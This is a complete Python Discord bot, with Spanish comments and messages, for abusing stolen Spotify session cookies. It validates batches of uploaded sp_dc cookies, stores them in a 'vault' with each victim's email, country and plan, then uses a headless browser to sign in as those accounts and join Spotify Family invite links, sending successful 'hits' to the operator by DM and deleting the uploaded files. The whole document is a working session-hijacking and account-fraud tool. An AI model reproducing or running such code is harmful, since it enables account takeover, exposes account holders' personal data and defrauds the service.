import os, re, json, time, sqlite3, asyncio, logging
from pathlib import Path
import httpx
import discord
from discord import app_commands
from discord.ext import commands
from playwright.async_api import async_playwright

# ---------------------------------------------------------------------------
# CONFIG
# ---------------------------------------------------------------------------
TOKEN = os.getenv("DISCORD_TOKEN", "")
HIT_USER_ID = int(os.getenv("HIT_USER_ID", "0") or "0")
PROXY = os.getenv("SPOTIFY_PROXY", "")
CONCURRENCY = int(os.getenv("SPOTIFY_CONCURRENCY", "2"))
SPOTIFY_DOMAIN = ".spotify.com"
DB = Path("/app/data/vault.db")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("sp-bot")

# ---------------------------------------------------------------------------
# BASE DE DATOS
# ---------------------------------------------------------------------------
def db():
    DB.parent.mkdir(parents=True, exist_ok=True)
    c = sqlite3.connect(DB)
    c.row_factory = sqlite3.Row
    return c

def init_db():
    with db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS cookies(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT, cookies_json TEXT, account_email TEXT,
            account_country TEXT, account_product TEXT,
            status TEXT DEFAULT 'unused', joined_url TEXT,
            joined_at REAL, created_at REAL)""")
        c.execute("""CREATE TABLE IF NOT EXISTS hits(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            cookie_id INTEGER, link TEXT, status TEXT, plan TEXT,
            account TEXT, detail TEXT, ts REAL)""")
        cols = [r[1] for r in c.execute("PRAGMA table_info(cookies)").fetchall()]
        for name, typ in [("account_country", "TEXT"), ("account_product", "TEXT")]:
            if name not in cols:
                c.execute(f"ALTER TABLE cookies ADD COLUMN {name} {typ}")
        c.commit()

def add_cookie(name, cookies, email=None, country=None, product=None):
    with db() as c:
        cur = c.execute(
            "INSERT INTO cookies(name,cookies_json,account_email,account_country,account_product,created_at) "
            "VALUES(?,?,?,?,?,?)",
            (name, json.dumps(cookies), email, country, product, time.time()))
        cid = cur.lastrowid; c.commit()
    return cid

def list_cookies():
    with db() as c:
        rows = c.execute("""SELECT id,name,account_email,account_country,account_product,
                            status,joined_url,joined_at FROM cookies ORDER BY id""").fetchall()
    return [dict(r) for r in rows]

def get_cookie(cid):
    with db() as c:
        row = c.execute("SELECT * FROM cookies WHERE id=?", (cid,)).fetchone()
    return dict(row) if row else None

def available_cookies():
    with db() as c:
        rows = c.execute("SELECT id,name,cookies_json FROM cookies WHERE status='unused' ORDER BY id").fetchall()
    return [{"id": r["id"], "name": r["name"], "cookies": json.loads(r["cookies_json"])} for r in rows]

def update_account_info(cid, email=None, country=None, product=None):
    with db() as c:
        c.execute("""UPDATE cookies SET
                     account_email=COALESCE(?,account_email),
                     account_country=COALESCE(?,account_country),
                     account_product=COALESCE(?,account_product)
                     WHERE id=?""", (email, country, product, cid))
        c.commit()

def mark_joined(cid, url, email=None, country=None, product=None):
    with db() as c:
        c.execute("""UPDATE cookies SET status='joined',joined_url=?,joined_at=?,
                     account_email=COALESCE(?,account_email),
                     account_country=COALESCE(?,account_country),
                     account_product=COALESCE(?,account_product)
                     WHERE id=?""", (url, time.time(), email, country, product, cid))
        c.commit()

def mark_invalid(cid):
    with db() as c:
        c.execute("UPDATE cookies SET status='invalid' WHERE id=?", (cid,)); c.commit()

def clean_invalid():
    with db() as c:
        n = c.execute("DELETE FROM cookies WHERE status='invalid'").rowcount
        c.commit()
    return n

def save_hit(cid, link, status, plan, account, detail):
    with db() as c:
        c.execute("INSERT INTO hits(cookie_id,link,status,plan,account,detail,ts) VALUES(?,?,?,?,?,?,?)",
                  (cid, link, status, plan, account, detail, time.time())); c.commit()

# ---------------------------------------------------------------------------
# PARSER DE COOKIES
# ---------------------------------------------------------------------------
def parse_cookies(text: str) -> dict:
    text = (text or "").strip()
    if not text:
        return {}
    if text.startswith("[") or text.startswith("{"):
        try:
            data = json.loads(text)
            if isinstance(data, list):
                return {c["name"]: c["value"] for c in data if "name" in c and "value" in c}
            if isinstance(data, dict):
                return {k: str(v) for k, v in data.items()}
        except Exception:
            pass
    if "\t" in text:
        out = {}
        for line in text.splitlines():
            if not line.strip() or line.startswith("#"):
                continue
            p = line.split("\t")
            if len(p) >= 7:
                out[p[5]] = p[6]
        if out:
            return out
    out = {}
    for pair in re.split(r"[;\n]", text):
        if "=" in pair:
            k, v = pair.strip().split("=", 1)
            if k and v:
                out[k.strip()] = v.strip()
    return out

def parse_multi_cookies(text: str) -> list[dict]:
    """
    Un TXT puede traer N cookies. Devuelve una lista de dicts.
    Estrategias: separadores (=== / --- / doble línea), o split por 'sp_dc='.
    """
    text = text.strip()
    if not text:
        return []
    blocks = re.split(r"\n\s*(?:={3,}|-{3,}|\*{3,})\s*\n|\n\s*\n+", text)
    result = []
    for b in blocks:
        b = b.strip()
        if not b:
            continue
        c = parse_cookies(b)
        if c:
            result.append(c)
    # Si solo hay 1 bloque pero múltiples sp_dc, cortar por sp_dc
    if len(result) <= 1 and text.count("sp_dc") > 1:
        parts = re.split(r"(?=sp_dc=)", text)
        result = []
        for p in parts:
            if "sp_dc" not in p:
                continue
            c = parse_cookies(p)
            if c:
                result.append(c)
    return result

# ---------------------------------------------------------------------------
# VALIDACIÓN RÁPIDA
# ---------------------------------------------------------------------------
TOKEN_URL = "https://open.spotify.com/get_access_token?reason=transport&productType=web_player"

async def get_access_token(cookies: dict):
    sp_dc = cookies.get("sp_dc")
    if not sp_dc:
        return None
    h = {"User-Agent": UA, "Cookie": f"sp_dc={sp_dc}"}
    try:
        async with httpx.AsyncClient(timeout=20, proxy=PROXY or None) as c:
            r = await c.get(TOKEN_URL, headers=h)
            if r.status_code != 200:
                return None
            data = r.json()
            if data.get("isAnonymous"):
                return None
            return data
    except Exception as e:
        log.warning(f"get_access_token error: {e}")
        return None

async def get_me(access_token: str):
    h = {"Authorization": f"Bearer {access_token}"}
    try:
        async with httpx.AsyncClient(timeout=20, proxy=PROXY or None) as c:
            r = await c.get("https://api.spotify.com/v1/me", headers=h)
            if r.status_code != 200:
                return None
            return r.json()
    except Exception as e:
        log.warning(f"get_me error: {e}")
        return None

async def fast_validate(cookies: dict):
    tok = await get_access_token(cookies)
    if not tok:
        return False, None
    me = await get_me(tok.get("accessToken", ""))
    return True, {
        "email": (me or {}).get("email"),
        "country": (me or {}).get("country"),
        "product": (me or {}).get("product"),
        "display_name": (me or {}).get("display_name"),
        "id": (me or {}).get("id"),
        "token_exp_ms": tok.get("accessTokenExpirationTimestampMs"),
    }

# ---------------------------------------------------------------------------
# CHECKER
# ---------------------------------------------------------------------------
FULL_PATTERNS = [
    "family plan you tried to join is full",
    "plan familiar al que intentas unirte está completo",
    "plan is full", "familia está llena", "no more spots",
    "capacity", "lleno", "completo",
]
EXPIRED_PATTERNS = [
    "invalid link", "link expired", "no longer valid",
    "enlace no es válido", "invitación ha expirado", "caducado",
    "out of tune", "expired",
]
JOINED_PATTERNS = [
    "welcome to family", "you're in", "you are in", "joined",
    "bienvenido", "disfruta", "success", "you've joined",
]
NEEDS_ADDRESS_PATTERNS = [
    "confirm your address", "confirma tu dirección", "enter your address",
    "ingresa tu dirección",
]
ALREADY_PATTERNS = [
    "already a member", "already in this plan", "ya eres miembro",
    "already part of a family", "ya perteneces",
]
CANT_JOIN_PATTERNS = [
    "you can't join this plan", "no puedes unirte a este plan",
    "can't join", "cannot join",
]
TWELVE_MONTH_PATTERNS = [
    "12 months", "12 meses", "can't join a different family",
    "can't join a different family or duo",
]
COUNTRY_PATTERNS = ["country", "país", "region", "región", "different country"]
QR_PATTERNS = [
    "scan the qr", "escanear el código", "qr code",
    "verification required", "verificación requerida",
]

async def _body(page) -> str:
    try:
        return (await page.locator("body").inner_text()).lower()
    except Exception:
        return ""

async def check_link(browser, cookies: dict, url: str, address: str | None = None):
    out = {"status": "unknown", "detail": "", "plan": None,
           "account": None, "country": None, "product": None, "final_url": None}

    ok, info = await fast_validate(cookies)
    if not ok:
        out["status"] = "invalid_cookie"
        out["detail"] = "sp_dc inválido o expirado"
        return out
    out["account"] = info.get("email")
    out["country"] = info.get("country")
    out["product"] = info.get("product")

    ctx = await browser.new_context(user_agent=UA, locale="en-US")
    join_responses = []
    try:
        await ctx.add_cookies([
            {"name": n, "value": v, "domain": SPOTIFY_DOMAIN, "path": "/", "secure": True}
            for n, v in cookies.items()
        ])
        page = await ctx.new_page()

        async def on_response(resp):
            if "/family/" in resp.url and resp.request.method in ("POST", "PUT"):
                join_responses.append(resp)
        page.on("response", on_response)

        await page.goto(url, wait_until="domcontentloaded", timeout=45000)
        await page.wait_for_timeout(3000)
        out["final_url"] = page.url

        if "/login" in page.url or "/signup" in page.url:
            out["status"] = "invalid_cookie"
            out["detail"] = "Redirigido a login (cookie muerta)"
            return out

        body = await _body(page)
        if any(p in body for p in FULL_PATTERNS):
            out["status"] = "full"; out["detail"] = "Plan lleno"; return out
        if any(p in body for p in EXPIRED_PATTERNS):
            out["status"] = "expired"; out["detail"] = "Link expirado"; return out
        if any(p in body for p in ALREADY_PATTERNS):
            out["status"] = "already_member"; out["plan"] = "Family"
            out["detail"] = "Ya está en un plan"; return out
        if any(p in body for p in TWELVE_MONTH_PATTERNS):
            out["status"] = "twelve_month"; out["detail"] = "Restricción de 12 meses"; return out
        if any(p in body for p in CANT_JOIN_PATTERNS):
            out["status"] = "cant_join"; out["detail"] = "No puedes unirte"; return out
        if any(p in body for p in QR_PATTERNS):
            out["status"] = "qr_required"; out["detail"] = "Requiere verificación QR"; return out

        accept = None
        for sel in [
            "button:has-text('Accept invite')", "button:has-text('Aceptar invitación')",
            "a:has-text('Accept invite')", "a:has-text('Aceptar invitación')",
            "button:has-text('Accept')", "button:has-text('Aceptar')",
            "button:has-text('Continue')", "button:has-text('Continuar')",
        ]:
            loc = page.locator(sel).first
            if await loc.count() > 0:
                accept = loc; break

        if accept is None:
            if any(p in body for p in NEEDS_ADDRESS_PATTERNS):
                out["status"] = "needs_address"; out["detail"] = "Pide dirección"; return out
            out["detail"] = "No se encontró botón de aceptar"
            return out

        await accept.click(timeout=10000)
        await page.wait_for_timeout(5000)
        out["final_url"] = page.url
        body = await _body(page)

        yes_btn = page.locator("button:has-text('Yes, continue'), button:has-text('Sí, continuar'), button:has-text('Yes')").first
        if await yes_btn.count() > 0:
            try:
                await yes_btn.click(timeout=5000)
                await page.wait_for_timeout(3000)
            except Exception:
                pass

        addr_input = page.locator(
            "input[name='address'], input[placeholder*='address' i], input[placeholder*='dirección' i], "
            "input[placeholder*='street' i], input[placeholder*='calle' i]"
        ).first
        if await addr_input.count() > 0 and address:
            await addr_input.fill(address)
            submit = page.locator("button[type='submit'], button:has-text('Confirm'), button:has-text('Confirmar'), button:has-text('Submit')").first
            if await submit.count() > 0:
                await submit.click()
                await page.wait_for_timeout(5000)
                body = await _body(page)

        if any(p in body for p in JOINED_PATTERNS):
            out["status"] = "joined"; out["plan"] = "Family"
            out["detail"] = "Unido al plan Familiar"
        elif any(p in body for p in FULL_PATTERNS):
            out["status"] = "full"; out["detail"] = "Plan lleno"
        elif any(p in body for p in EXPIRED_PATTERNS):
            out["status"] = "expired"; out["detail"] = "Link expirado"
        elif any(p in body for p in TWELVE_MONTH_PATTERNS):
            out["status"] = "twelve_month"; out["detail"] = "Restricción de 12 meses"
        elif any(p in body for p in CANT_JOIN_PATTERNS):
            out["status"] = "cant_join"; out["detail"] = "No puedes unirte"
        elif any(p in body for p in QR_PATTERNS):
            out["status"] = "qr_required"; out["detail"] = "Requiere QR"
        elif any(p in body for p in COUNTRY_PATTERNS) and "address" not in body:
            out["status"] = "country_mismatch"; out["detail"] = "País no coincide"
        elif any(p in body for p in NEEDS_ADDRESS_PATTERNS) and not address:
            out["status"] = "needs_address"; out["detail"] = "Pide dirección"
        elif any(p in body for p in ALREADY_PATTERNS):
            out["status"] = "already_member"; out["plan"] = "Family"
            out["detail"] = "Ya es miembro"
        else:
            for resp in join_responses:
                try:
                    st = resp.status
                    txt = (await resp.text()).lower()
                    if st in (200, 201, 204) and "full" not in txt:
                        out["status"] = "joined"; out["plan"] = "Family"
                        out["detail"] = f"Join OK (HTTP {st})"; break
                    if "full" in txt or st in (409, 403):
                        out["status"] = "full"; out["detail"] = f"Join falló (HTTP {st})"; break
                    if "12 months" in txt or "twelve" in txt:
                        out["status"] = "twelve_month"; out["detail"] = "Restricción 12 meses"; break
                except Exception:
                    pass
            if out["status"] == "unknown":
                out["detail"] = "Resultado no reconocido"
        return out
    except Exception as e:
        out["status"] = "error"; out["detail"] = str(e); return out
    finally:
        try: await ctx.close()
        except Exception: pass

# ---------------------------------------------------------------------------
# DISCORD
# ---------------------------------------------------------------------------
intents = discord.Intents.default()
intents.message_content = True  # IMPORTANTE: para leer mensajes con adjuntos
bot = commands.Bot(command_prefix="!", intents=intents)
tree = bot.tree

_pw = None
_browser = None
_lock = asyncio.Lock()
_sem = asyncio.Semaphore(CONCURRENCY)

async def get_browser():
    global _pw, _browser
    async with _lock:
        if _browser: return _browser
        _pw = await async_playwright().start()
        _browser = await _pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"])
        return _browser

STATUS_EMOJI = {
    "joined": "🎉", "full": "❌", "expired": "⏰", "invalid_cookie": "🚫",
    "needs_address": "⚠️", "already_member": "ℹ️", "cant_join": "🚫",
    "twelve_month": "⛔", "country_mismatch": "🌍", "qr_required": "📱",
    "unknown": "❓", "error": "💥",
}
STATUS_COLOR = {
    "joined": 0x1DB954, "full": 0xF87171, "expired": 0xFBBF24,
    "invalid_cookie": 0x9CA3AF, "needs_address": 0xF97316,
    "already_member": 0x60A5FA, "cant_join": 0xEF4444,
    "twelve_month": 0xB91C1C, "country_mismatch": 0xA855F7,
    "qr_required": 0x8B5CF6, "unknown": 0x6B7280, "error": 0xDC2626,
}

def build_embed(cid, name, link, r):
    st = r["status"]
    emoji = STATUS_EMOJI.get(st, "❓")
    embed = discord.Embed(
        title=f"{emoji} Spotify Family — {st.upper()}",
        description=r.get("detail", ""),
        color=STATUS_COLOR.get(st, 0x6B7280),
        timestamp=discord.utils.utcnow())
    embed.add_field(name="Plan", value=r.get("plan") or "Family", inline=True)
    embed.add_field(name="Cookie", value=f"#{cid} `{name}`", inline=True)
    if r.get("account"): embed.add_field(name="Cuenta", value=r["account"], inline=True)
    if r.get("country"): embed.add_field(name="País", value=r["country"], inline=True)
    if r.get("product"): embed.add_field(name="Producto", value=r["product"], inline=True)
    embed.add_field(name="Invitación", value=f"```{link[:180]}```", inline=False)
    return embed

async def send_dm(target_user, embed):
    """Envía DM al usuario target. Si HIT_USER_ID está configurado, también a esa persona."""
    targets = []
    if target_user:
        targets.append(target_user)
    if HIT_USER_ID and (not target_user or HIT_USER_ID != target_user.id):
        try:
            targets.append(await bot.fetch_user(HIT_USER_ID))
        except Exception:
            pass
    for t in targets:
        try:
            await t.send(embed=embed)
        except Exception as e:
            log.warning(f"DM failed to {t}: {e}")

# ---------------------------------------------------------------------------
# PENDING UPLOADS (user_id → (tipo, target_user))
# ---------------------------------------------------------------------------
pending_upload: dict[int, tuple[str, discord.abc.User]] = {}

# ---------------------------------------------------------------------------
# PROCESADORES
# ---------------------------------------------------------------------------
async def process_cookies_file(channel, raw_text: str, target_user: discord.abc.User):
    blocks = parse_multi_cookies(raw_text)
    if not blocks:
        try:
            await target_user.send("❌ El archivo no contiene cookies válidas.")
        except Exception:
            await channel.send("❌ El archivo no contiene cookies válidas.")
        return

    added, invalid, lines = 0, 0, []
    for i, cookies in enumerate(blocks, 1):
        ok, info = await fast_validate(cookies)
        if ok:
            name = f"auto_{i}_{info.get('country') or '??'}"
            cid = add_cookie(name, cookies, email=info.get("email"),
                             country=info.get("country"), product=info.get("product"))
            added += 1
            lines.append(f"✅ `#{cid}` **{name}** · 📧 `{info.get('email')}` · 🌍 `{info.get('country')}` · 🎫 `{info.get('product')}`")
        else:
            invalid += 1
            lines.append(f"❌ Bloque #{i} — cookie inválida")

    embed = discord.Embed(
        title=f"📦 Cookies procesadas — {added} válidas / {invalid} inválidas",
        description="\n".join(lines[:25]) + ("\n... truncado" if len(lines) > 25 else ""),
        color=0x1DB954 if added else 0xF87171)
    try:
        await target_user.send(embed=embed)
    except Exception:
        await channel.send(embed=embed)

async def process_links_file(channel, raw_text: str, target_user: discord.abc.User):
    cookies = available_cookies()
    if not cookies:
        msg = "❌ No hay cookies disponibles. Sube primero un TXT de cookies."
        try: await target_user.send(msg)
        except Exception: await channel.send(msg)
        return

    entries, link, addr = [], None, None
    for line in raw_text.splitlines():
        line = line.strip()
        if not line: continue
        m = re.search(r"https://www\.spotify\.com/family/join/invite/[A-Za-z0-9]+/?", line)
        if m:
            if link: entries.append((link, addr))
            link, addr = m.group(0), None
        elif "Address:" in line:
            addr = line.split("Address:", 1)[1].strip()
            if addr.lower() in ("not found", "n/a", "unknown", ""):
                addr = None
    if link: entries.append((link, addr))
    if not entries:
        msg = "❌ No se encontraron links de Spotify Family en el archivo."
        try: await target_user.send(msg)
        except Exception: await channel.send(msg)
        return

    browser = await get_browser()
    available = list(cookies)
    joined, summary = 0, []

    for idx, (url, add) in enumerate(entries, 1):
        if not available:
            summary.append(f"⚠️ Se acabaron las cookies en #{idx}"); break
        for c in list(available):
            async with _sem:
                r = await check_link(browser, c["cookies"], url, address=add)
            st = r["status"]
            if st == "joined":
                mark_joined(c["id"], url, r.get("account"), r.get("country"), r.get("product"))
                save_hit(c["id"], url, "joined", r.get("plan"), r.get("account"), r.get("detail", ""))
                await send_dm(target_user, build_embed(c["id"], c["name"], url, r))
                available.remove(c); joined += 1
                summary.append(f"🎉 #{idx} unida por `{c['name']}`")
                break
            elif st in ("full", "expired", "already_member", "cant_join",
                        "twelve_month", "qr_required", "country_mismatch"):
                summary.append(f"{STATUS_EMOJI[st]} #{idx} {st}")
                break
            elif st == "invalid_cookie":
                mark_invalid(c["id"]); available.remove(c); continue
            else:
                continue

    embed = discord.Embed(
        title=f"🎵 Chequeo completo — {joined}/{len(entries)} unidas",
        description="\n".join(summary[:25]) + ("\n... truncado" if len(summary) > 25 else ""),
        color=0x1DB954 if joined else 0x6B7280)
    try:
        await target_user.send(embed=embed)
    except Exception:
        await channel.send(embed=embed)

# ---------------------------------------------------------------------------
# MODAL: chequear link individual (sigue existiendo)
# ---------------------------------------------------------------------------
class ModalCheckLink(discord.ui.Modal, title="🔗 Chequear un Link"):
    url_input = discord.ui.TextInput(
        label="URL de invitación",
        placeholder="https://www.spotify.com/family/join/invite/...",
        max_length=500)
    addr_input = discord.ui.TextInput(
        label="Dirección (opcional)",
        placeholder="Si el link la pide, pégala aquí",
        required=False, max_length=500)

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(thinking=True)
        cookies = available_cookies()
        if not cookies:
            await interaction.followup.send("❌ No hay cookies disponibles."); return
        browser = await get_browser()
        for c in cookies:
            async with _sem:
                r = await check_link(browser, c["cookies"], self.url_input.value.strip(),
                                     address=self.addr_input.value.strip() or None)
            if r["status"] == "joined":
                mark_joined(c["id"], self.url_input.value.strip(), r.get("account"),
                            r.get("country"), r.get("product"))
                save_hit(c["id"], self.url_input.value.strip(), "joined", r.get("plan"),
                         r.get("account"), r.get("detail", ""))
                await send_dm(interaction.user,
                              build_embed(c["id"], c["name"], self.url_input.value.strip(), r))
                await interaction.followup.send(f"🎉 Unida con `{c['name']}`. Hit enviado a tu DM.")
                return
            if r["status"] in ("full", "expired", "already_member", "cant_join",
                               "twelve_month", "qr_required", "country_mismatch"):
                await interaction.followup.send(
                    embed=build_embed(c["id"], c["name"], self.url_input.value.strip(), r))
                return
            if r["status"] == "invalid_cookie":
                mark_invalid(c["id"]); continue
        await interaction.followup.send("Ninguna cookie pudo unirse.")

# ---------------------------------------------------------------------------
# PANEL
# ---------------------------------------------------------------------------
def build_vault_embed():
    items = list_cookies()
    if not items:
        return discord.Embed(
            title="📭 Vault vacío",
            description="No hay cookies guardadas. Usa **📥 Subir Cookies TXT**.",
            color=0x6B7280)
    lines = []
    for c in items:
        emoji = {"unused": "🟢", "joined": "🎉", "invalid": "❌"}.get(c["status"], "⚪")
        st_es = {"unused": "disponible", "joined": "unida", "invalid": "inválida"}.get(c["status"], c["status"])
        line = f"{emoji} `#{c['id']}` **{c['name']}** — {st_es}"
        if c.get("account_email"): line += f" · `{c['account_email']}`"
        if c.get("account_country"): line += f" · 🌍 `{c['account_country']}`"
        if c.get("account_product"): line += f" · 🎫 `{c['account_product']}`"
        lines.append(line)
    disponibles = sum(1 for c in items if c["status"] == "unused")
    return discord.Embed(
        title=f"🗂️ Vault de Cookies ({len(items)})",
        description="\n".join(lines) + f"\n\n**Disponibles para join:** {disponibles}",
        color=0x1DB954)

class PanelView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(label="📥 Subir Cookies TXT", style=discord.ButtonStyle.success,
                       custom_id="panel_upload_cookies")
    async def btn_upload_cookies(self, interaction: discord.Interaction, button: discord.ui.Button):
        pending_upload[interaction.user.id] = ("cookies", interaction.user)
        await interaction.response.send_message(
            "📥 **Envía ahora el archivo `.txt` con las cookies** en este canal.\n"
            "El bot lo procesará, agregará cada cookie válida al vault y **borrará tu mensaje**.",
            ephemeral=True)

    @discord.ui.button(label="📄 Subir Links TXT", style=discord.ButtonStyle.primary,
                       custom_id="panel_upload_links")
    async def btn_upload_links(self, interaction: discord.Interaction, button: discord.ui.Button):
        pending_upload[interaction.user.id] = ("links", interaction.user)
        await interaction.response.send_message(
            "📄 **Envía ahora el archivo `.txt` con los links** (`Link:` + `Address:`).\n"
            "El bot separará cada link, los chequeará y **borrará tu mensaje**.\n"
            "Los hits van a tu DM.",
            ephemeral=True)

    @discord.ui.button(label="📋 Ver Vault", style=discord.ButtonStyle.primary,
                       custom_id="panel_vault")
    async def btn_vault(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_message(embed=build_vault_embed(), ephemeral=True)

    @discord.ui.button(label="🔗 Chequear Link", style=discord.ButtonStyle.secondary,
                       custom_id="panel_checklink")
    async def btn_checklink(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(ModalCheckLink())

    @discord.ui.button(label="🧹 Limpiar Inválidas", style=discord.ButtonStyle.danger,
                       custom_id="panel_clean")
    async def btn_clean(self, interaction: discord.Interaction, button: discord.ui.Button):
        n = clean_invalid()
        await interaction.response.send_message(f"🧹 Se eliminaron {n} cookies inválidas.", ephemeral=True)

    @discord.ui.button(label="🔄 Actualizar", style=discord.ButtonStyle.secondary,
                       custom_id="panel_refresh", row=1)
    async def btn_refresh(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_message(embed=build_vault_embed(), ephemeral=True)

def panel_embed():
    embed = discord.Embed(
        title="🎵 Panel de Spotify Family",
        description=(
            "**📥 Subir Cookies TXT** — sube un .txt con una o varias cookies; se guardan las válidas\n"
            "**📄 Subir Links TXT** — sube un .txt con links `Link:` + `Address:`; el bot los separa y chequea\n"
            "**📋 Ver Vault** — lista de cookies\n"
            "**🔗 Chequear Link** — pega una URL manualmente\n"
            "**🧹 Limpiar Inválidas** — borra cookies muertas\n"
            "**🔄 Actualizar** — refresca el vault\n\n"
            "⚠️ **El bot necesita el permiso `Gestionar mensajes`** en este canal para borrar los TXT que subas.\n"
            "📬 Los hits y resúmenes llegan a tu **DM**."
        ),
        color=0x1DB954)
    return embed

@tree.command(name="panel", description="Abre el panel de botones")
async def panel_cmd(interaction: discord.Interaction):
    await interaction.response.send_message(embed=panel_embed(), view=PanelView())

# ---------------------------------------------------------------------------
# EVENTOS
# ---------------------------------------------------------------------------
@bot.event
async def on_ready():
    init_db()
    await tree.sync()
    bot.add_view(PanelView())
    log.info(f"✅ Bot listo como {bot.user}")

@bot.event
async def on_message(message: discord.Message):
    if message.author.bot:
        return

    # Captura de archivo tras apretar un botón de subida
    if message.author.id in pending_upload and message.attachments:
        tipo, target = pending_upload.pop(message.author.id)
        att = message.attachments[0]

        if not att.filename.lower().endswith((".txt", ".json")):
            await message.channel.send("❌ Solo acepto `.txt` o `.json`.")
            return

        try:
            raw = (await att.read()).decode("utf-8", errors="ignore")
        except Exception as e:
            await message.channel.send(f"❌ Error leyendo archivo: {e}")
            return

        # Borrar el mensaje del usuario (requiere Manage Messages)
        deleted = False
        try:
            await message.delete()
            deleted = True
        except discord.Forbidden:
            log.warning("No permiso para borrar mensaje (falta Manage Messages)")
        except Exception as e:
            log.warning(f"Error borrando mensaje: {e}")

        # Procesar en background para no bloquear
        if tipo == "cookies":
            asyncio.create_task(process_cookies_file(message.channel, raw, target))
        elif tipo == "links":
            asyncio.create_task(process_links_file(message.channel, raw, target))

        if not deleted:
            try:
                await message.channel.send(
                    "⚠️ No pude borrar tu archivo (falta permiso `Gestionar mensajes`). "
                    "Bórralo manualmente.", delete_after=15)
            except Exception:
                pass
        return

    await bot.process_commands(message)

if __name__ == "__main__":
    bot.run(TOKEN)
